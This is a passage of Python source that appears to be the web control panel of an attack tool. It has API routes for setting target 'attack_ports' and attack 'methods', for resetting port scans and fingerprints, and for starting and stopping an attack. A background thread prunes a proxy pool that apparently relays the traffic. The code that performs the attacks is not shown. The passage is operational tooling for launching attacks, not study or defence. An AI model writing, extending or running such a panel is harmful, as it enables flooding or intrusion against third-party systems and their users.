            pl = sorted({p for p in pl if 0 < p < 65536})
            STATE["attack_ports"] = pl
            save_state()
            return self._json({"ok": True, "ports": pl})
        if p == "/api/methods":
            seen = []
            for m in data.get("methods", []):
                if m in VALID_METHODS and m not in seen:
                    seen.append(m)
            picked = seen
            STATE["methods"] = picked
            save_state()
            return self._json({"ok": True, "methods": picked})
        if p == "/api/reset_scan":
            for k in ("scan_ports", "attack_ports", "probe"):
                STATE[k] = []
            STATE["fingerprints"] = {}
            STATE["scan_time"] = 0
            STATE["scan_progress"] = 0
            STATE["scan_status"] = "idle"
            return self._json({"ok": True})
        if p == "/api/start":
            return self._json(start_attack())
        if p == "/api/stop":
            return self._json(stop_attack())
        self._json({"ok": False, "msg": "unknown"}, 404)


def _auto_pool_clean_loop():
    """后台定时检查：代理池里有连不上的代理就自动清理，只保留可用。"""
    while True:
        try:
            time.sleep(int(os.environ.get("POOL_CLEAN_INTERVAL", "1800")))
            log_path = os.path.join(ROOT, "proxy_clean.log")
            mtime = os.path.getmtime(log_path) if os.path.exists(log_path) else 0
            if time.time() - mtime < 1500:
                continue  # 刚清理过
            if proxy_count() < 10:
                continue
            start_pool_clean()
        except Exception:
            pass
        time.sleep(60)


if __name__ == "__main__":
    load_state()
    print(f"panel on :{PORT}", flush=True)
    if os.environ.get("POOL_AUTO_CLEAN", "1") == "1":
        threading.Thread(target=_auto_pool_clean_loop, daemon=True).start()
    ThreadingHTTPServer(("0.0.0.0", PORT), H).serve_forever()
